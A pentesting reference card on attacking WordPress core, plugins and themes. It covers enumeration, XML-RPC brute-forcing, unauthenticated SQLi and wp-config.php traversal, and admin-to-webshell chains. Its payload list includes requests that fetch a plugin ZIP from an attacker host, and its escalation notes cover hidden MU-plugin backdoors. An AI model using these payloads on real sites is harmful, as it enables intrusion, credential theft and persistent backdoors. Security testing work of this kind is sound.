# WordPress Core, Plugin & Theme Pentesting

`network-services-pentesting/pentesting-web/wordpress.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/wordpress.md)

> Full WordPress attack surface map — version/user/plugin enumeration, XML-RPC abuse, REST/AJAX authz flaws, and admin→RCE plus modern pre-auth chains (batch-route SQLi, login-parser XSS2Shell, theme-selector Click2Shell) ending in webshell/account-takeover.

## Fire when you see (fingerprints)
- HTML source contains `<meta name="generator" content="WordPress X.Y">`
- URLs under `/wp-content/uploads/`, `/wp-content/plugins/`, `/wp-content/themes/`, `/wp-includes/`
- Login paths `/wp-login.php`, `/wp-admin/`, `/wp-admin.php`, `/login/`
- `/license.txt`, `/readme.html`, `/wp-sitemap.xml` (WP>=5.5) present
- `?ver=` query strings on enqueued CSS/JS assets
- `/xmlrpc.php` responds to POST methodCall
- `/wp-json/` REST index reachable; routes like `/wp-json/wp/v2/users`, `/wp-json/wp/v2/pages`
- `/?author=1` returns 200/30x (valid id) vs 400 (invalid)
- `admin-ajax.php?action=...` and `admin-post.php?task=...` endpoints
- `bricksData.nonce` or page-builder nonce printed into public HTML
- `wp-config.php.bak` / backup-plugin archives in web-served dirs


## Detection
- Grep page source: `curl https://victim.com/ | grep 'content="WordPress'`
- Enumerate plugins/themes from HTML: grep `wp-content/plugins/` and `wp-content/themes` in page; extract `?ver=` for versions
- User ID brute: `curl -s -I -X GET http://blog/?author=1` — 200/30X=valid, 400=invalid
- REST user enum: `curl /wp-json/wp/v2/users` and `/wp-json/oembed/1.0/embed?url=POST-URL` (only users who posted)
- `/wp-login.php` returns different message when username exists vs not
- XML-RPC alive check: POST `system.listMethods` to `/xmlrpc.php`
- Backup enum: `wpscan --url T -e cb,dbe,bf`; confirm content not just 200 status
- Automated: `cmsmap -s`, `wpscan --rua -e ap,at,tt,cb,dbe,u,m`, nuclei wordpress-workflow.yaml (verify matches manually)
- REST route discovery for backdoors: `curl /wp-json/ | jq -r '.routes|keys[]' | grep -Ei 'upload|file|wp-sec'`
- Check Must-Use plugins separately: `wp plugin list --status=must-use` and filesystem `wp-content/mu-plugins`


## Exploitation
- XML-RPC credential brute via `wp.getUsersBlogs`/`wp.getCategories`/`metaWeblog.getUsersBlogs`; batch many creds in one `system.multicall` request
- XML-RPC `wp.uploadFile` media upload with valid creds+capability
- XML-RPC `pingback.ping` for SSRF/reflected-traffic/port-probing (version-dependent URL validation) and multicall-amplified DDoS
- XML-RPC login to bypass 2FA (XML-RPC path doesn't support 2FA) with valid creds
- Panel RCE: admin → Appearance → Theme Editor → edit 404.php to PHP shell, request `/wp-content/themes/<theme>/404.php`
- Plugin RCE: upload malicious/vulnerable .php plugin ZIP (e.g. reflex-gallery) via Dashboard>Plugins>Upload, activate, access shell in Media
- Edit ACTIVE plugin PHP even when direct access `.htaccess`-403'd — a WP route still loads it during bootstrap
- Pre-auth batch-route confusion (WP 6.9.0-6.9.4 / 7.0.0-7.0.1): nested `POST /wp-json/batch/v1` shifts parallel handler/validation arrays so a scalar reaches `author__not_in` NOT IN() in WP_Query → UNION SQLi → forged wp_posts → customize_changeset admin-id assumption → REST admin creation → plugin PHP upload
- XSS2Shell (core <7.0.3): login parser differential turns `log=` value into DOM on wp-login.php → DOM clobbering of `ajaxurl` via `<area>` + SOME → steal Application Password → unfiltered_html + plugin ZIP upload → RCE
- Click2Shell (core <7.1.1): `theme-install.php?theme=<slug>"]>*>*>*/*` selector injection makes theme.js `$(selector).trigger('click')` force genuine Install with admin nonce; then Customizer loads inactive theme functions.php to reach unsafe `wp_ajax_` installer accepting remote ZIP
- wp_ajax_nopriv_ handlers reachable unauthenticated → arbitrary file delete (Litho `fontfamily=../../../wp-config.php`), file download/LFI, privesc
- Trusted-header REST impersonation (WooCommerce Payments <=5.6.1): `X-Wcpay-Platform-Checkout-User: 1` → `POST /wp-json/wp/v2/users` roles=[administrator]
- Cookie-trusted user switch on public init (Service Finder sf-booking): `GET /?switch_back=1` + `Cookie: original_user_id=1` → auth as any UID
- Unauth REST key minting (SureTriggers <=1.0.82): POST connection/create-wp-connection {username:admin} → use minted key to create admin
- Nonce-as-authz misuse (FunnelKit, Motors theme): nonce passes but no `current_user_can('install_plugins')` → arbitrary remote plugin install/activate → RCE
- Unauth SQLi: WP Job Portal savecategory `parentid`, Depicter Slider `s` UNION param
- Unauth path traversal download: WP Job Portal downloadcustomfile `file_name=../../../wp-config.php`; Kubio LFI `__kubio-site-edit-iframe-classic-template=../../../../wp-config.php`
- Social-login AJAX fallback (Jobmonster <=4.7.9): `using=bogus&id=<victim_email>` → wp_set_auth_cookie → ATO
- Bricks Builder <=1.9.6: public `bricksData.nonce` + `POST /wp-json/bricks/v1/render_element` with `loopElement.settings.query.queryEditor` → eval() unauth PHP


## Escalation
- Unauth SQLi → password-hash disclosure → account takeover without the full admin-creation chain
- Admin creds → theme/plugin editor → PHP webshell → OS command execution
- XSS → RCE via WPXStrike/WPXStrike (create user, upload backdoor plugin, edit built-in plugin/theme)
- MU-plugin persistence: drop PHP in `wp-content/mu-plugins` (auto-loaded, hidden from Plugins list, no update notices); pair with hidden REST upload backdoor route (e.g. `wp-sec/v1/upload`)
- Post-exploit DB: `select concat_ws(':',user_login,user_pass) from wp_users`; reset admin `UPDATE wp_users SET user_pass=MD5('x') WHERE ID=1`
- wp-config.php disclosure → DB creds + auth keys/salts → cookie forgery / DB access


## Bypasses
- Edit active plugin to run even when direct-file HTTP returns 403 (WP bootstrap loads it)
- Nested batch call bypasses batch/v1 restriction against GET subrequests
- Nesting bypasses the route/schema binding so scalar reaches NOT IN() SQL sink
- Generic edge WAFs (SQLi/XSS/LFI tuned) miss WP-specific logic/auth bugs — send clean payloads to `admin-ajax.php?action=`, `wp-json/<ns>/<route>`, shortcodes; exercise nopriv/permissive-permission_callback paths first
- `_envelope=1` keeps outer REST response 200 while inner is an error (XSS2Shell)
- External object caching can block the UNION/RCE route but not the underlying batch/SQLi bugs
- One-bit flip of `wp-includes/user.php` password-check condition (CTF-only)


## Payloads
```
curl -s -I -X GET http://blog/?author=1
<methodCall><methodName>system.listMethods</methodName><params></params></methodCall>
<methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value>admin</value></param><param><value>pass</value></param></params></methodCall>
<methodCall><methodName>pingback.ping</methodName><params><param><value><string>http://attacker:port</string></value></param><param><value><string>http://valid-blog-post</string></value></param></params></methodCall>
GET /wp-json/oembed/1.0/proxy?url=https://<collab>/
GET /wp-admin/theme-install.php?theme=twentytwenty%22%5D%3E%2A%3E%2A%3E%2A%2F%2A
log=< area id=ajaxurl href="/?rest_route=/&_method=GET&_jsonp=alert&_envelope=1">< div id=color-picker class=reset-pass-submit>< button class="wp-generate-pw color-option">X (wp-login.php POST)
POST /wp-json/wp/v2/users  + header X-Wcpay-Platform-Checkout-User: 1  body {"roles":["administrator"]}
GET /?switch_back=1  Cookie: original_user_id=1
curl -X POST /wp-admin/admin-ajax.php -d 'action=litho_remove_font_family_action_data' -d 'fontfamily=../../../wp-config.php'
curl -G /wp-admin/admin-post.php --data-urlencode task=downloadcustomfile --data-urlencode _wpnonce=<n> --data-urlencode file_name=../../../wp-config.php
admin-ajax.php action=depicter_search  s=' UNION SELECT user_login,user_pass FROM wp_users-- -
/?__kubio-site-edit-iframe-classic-template=../../../../wp-config.php
POST /wp-json/bricks/v1/render_element with loopElement.settings.query.queryEditor + useQueryEditor:true
POST /wp-admin/admin-ajax.php action=mvl_theme_install_base&nonce=<leaked>&plugin=https://attacker/motors-car-dealership-classified-listings.zip
```


## Tools
- wpscan (-e ap,at,tt,cb,dbe,u,m; bf/cb/dbe backup enum; --api-token)
- cmsmap
- nuclei (wordpress-workflow.yaml)
- Metasploit exploit/unix/webapp/wp_admin_shell_upload
- wpxploit (XML-RPC)
- QuickPress / t0gu (pingback + oembed proxy SSRF checks)
- WPXStrike (XSS→RCE)
- wp2shell.py PoC (check / --confirm-sqli / read --preset users)
- wp-cli (`wp plugin list --status=must-use`)


## Notes
- permission_callback => '__return_true' skips all REST auth; wp_verify_nonce is CSRF only, NOT authorization — always needs current_user_can()
- wp_ajax_nopriv_ registration makes a callback unauthenticated-reachable
- Version string alone is NOT proof of reachability — security backports (e.g. 7.0.3, 7.1.1) can fix without version bump; verify build/backport
- wp-config.php holds DB creds + AUTH keys/salts + table prefix + debug flags — highest-value disclosure
- Default roles Admin/Editor/Author/Contributor/Subscriber but plugins alter capabilities — test capability not role name
- Hunt indicators for XSS2Shell: `log` values with `<` + whitespace before area/div/button; REST combining _jsonp+_method+_envelope; new Application Passwords; plugin ZIP upload after REST page create
- Source-review pattern: trace URL/fragment values into jQuery selector APIs then `.click()/.trigger()`; compare how each consumer normalizes (parser-differential)


## Diagrams to review (not in text)
- `https://h3llwings.files.wordpress.com/2019/01/list-of-functions.png` — Screenshot of XML-RPC system.listMethods output; open to see which brute-forceable methods (wp.getUsersBlogs etc.) and pingback.ping are actually present
  https://h3llwings.files.wordpress.com/2019/01/list-of-functions.png
- `../../images/image (628).png` — Figure of a system.multicall request batching multiple credential attempts in one XML-RPC call; open to see exact multicall XML structure
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (628).png
- `../../images/image (365).png` — Screenshot of the oembed proxy SSRF 'does not work' response; open to learn the negative-result response shape to distinguish from a working SSRF
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (365).png
- `../../images/image (183).png` — Screenshot of creating the PHP backdoor/plugin file; open to see the exact backdoor plugin header/payload used
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (183).png


## Related
- pentesting-web/sql-injection (UNION-based extraction)
- pentesting-web/account-takeover
- pentesting-web/xss-cross-site-scripting/dom-clobbering
- pentesting-web/xss-cross-site-scripting/some-same-origin-method-execution
- pentesting-web/xss-cross-site-scripting/dom-xss
- pentesting-web/csrf-cross-site-request-forgery
- pentesting-web/web-vulnerabilities-methodology
- generic-methodologies-and-resources/phishing-methodology/clipboard-hijacking



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- ASE 'View Admin as Role' stale-role-restoration privesc (raw ~line 662): reset path trusts $_REQUEST['reset-for'] + a plugin option array (viewing_admin_as_role_are) with NO current_user_can()/nonce, re-adding saved roles from user meta _asenha_view_admin_as_original_roles. Distinct reusable authz pattern (role-switch restore). Card should add it to Exploitation + the source-review tell: role-switcher restore paths that read $_REQUEST and call add_role()/remove_role() without cap+nonce.
- WPvivid Backup <=0.9.123 predictable-key + filename-traversal file write (raw ~line 563): failed RSA decrypt passes false into Rijndael key setup = null-byte key; wpvivid_action=send_to_site also trusts the decrypted filename, so traversal writes PHP outside the backup dir. Distinct crypto-failure + arbitrary-file-write-to-RCE pattern (gated on the optional 'receive backup from another site' feature + 24h key). Card lists other plugin CVEs but omits this one entirely.
